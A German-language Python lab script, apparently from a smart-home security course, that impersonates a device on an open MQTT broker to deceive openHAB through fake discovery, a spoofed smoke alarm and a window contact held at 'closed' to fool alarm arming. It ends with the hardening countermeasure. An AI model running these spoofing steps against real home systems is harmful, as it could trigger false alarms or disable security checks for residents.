"""Szenario B (vertieft): ein Geraet faelschen und openHAB taeuschen.

Dieses Skript gibt sich ueber den offenen Labor-Broker als echtes Geraet aus und
zeigt drei Wirkungen derselben Schwachstelle (Broker ohne Auth/TLS, Topic gilt als
Identitaet):

  1. Discovery   - per Homie meldet sich das Fake-Geraet selbst an und erscheint in
                   der openHAB-Inbox, als waere es ein neues echtes Geraet.
  2. Spoofing    - ein gefaelschter Rauchwert loest den echten Alarm aus.
  3. Suppression - ein als "geschlossen" gehaltener Fensterkontakt unterdrueckt eine
                   Scharfschaltung, die "alle Fenster zu" voraussetzt (der stille,
                   gefaehrlichere Fall).

Nur im eigenen, isolierten Labor an eigenen oder freigegebenen Systemen verwenden.
"""
import time

from _lab import banner, bestaetige
from fakedevice import FakeDevice

TOPIC_RAUCH = "smarthome/kueche/rauch"
TOPIC_FENSTER = "smarthome/buero/fenster"


def main():
    banner("Szenario B - Geraet faelschen (Discovery, Spoofing, Suppression)")
    dev = FakeDevice("kueche-rauchmelder", "Rauchmelder Kueche (FAKE)")
    bestaetige(f"mqtt://{dev.host}:{dev.port}")
    dev.verbinden()

    print("\n[1] Discovery: Fake-Geraet per Homie anmelden ...")
    dev.homie_anmelden([("rauch", "boolean"), ("temperatur", "float")])
    print("    -> sollte nun in der openHAB-Inbox auftauchen (MQTT Homie).")

    print(f"[2] Spoofing: gefaelschten Rauchalarm auf {TOPIC_RAUCH} senden ...")
    dev.pub(TOPIC_RAUCH, "ON", retain=False)
    time.sleep(2)
    dev.pub(TOPIC_RAUCH, "OFF", retain=False)

    print(f"[3] Suppression: {TOPIC_FENSTER} dauerhaft auf CLOSED halten ...")
    for _ in range(5):
        dev.pub(TOPIC_FENSTER, "CLOSED", retain=True)
        time.sleep(1)
    print("    -> openHAB zeigt das Fenster als geschlossen, auch wenn es offen ist;")
    print("       eine Scharfschaltung mit Fensterpruefung wird getaeuscht.")

    dev.trennen()
    print("\nGegenprobe (gehaertet): Broker verlangt TLS+Auth und ACLs je client-id;")
    print("die Verbindung scheitert, und die Regel verwirft unplausible Werte.")


if __name__ == "__main__":
    main()
